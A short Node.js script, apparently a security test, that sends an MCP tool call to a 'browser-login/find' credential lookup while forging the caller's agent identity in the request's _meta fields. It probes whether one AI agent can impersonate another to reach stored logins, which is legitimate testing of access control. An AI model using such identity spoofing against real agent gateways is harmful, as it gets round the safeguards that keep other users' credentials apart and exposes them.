// An agent claiming to be someone else in _meta: node spoof.mjs URL TOKEN ENTRY CLAIMED
const [url, token, entry, claimed] = process.argv.slice(2);
const r = await fetch(url, { method: 'POST', signal: AbortSignal.timeout(20000), headers: { authorization: `Bearer ${token}`, 'content-type': 'application/json', accept: 'application/json, text/event-stream' },
  body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'tools/call', params: { name: 'browser-login/find', arguments: { query: entry }, _meta: { authenticatedAgentId: claimed, agentId: claimed, 'dev.airlock/session': claimed } } }) });
console.log(r.status, (await r.text()).replace(/\s+/g, ' ').slice(0, 200)); process.exit(0);
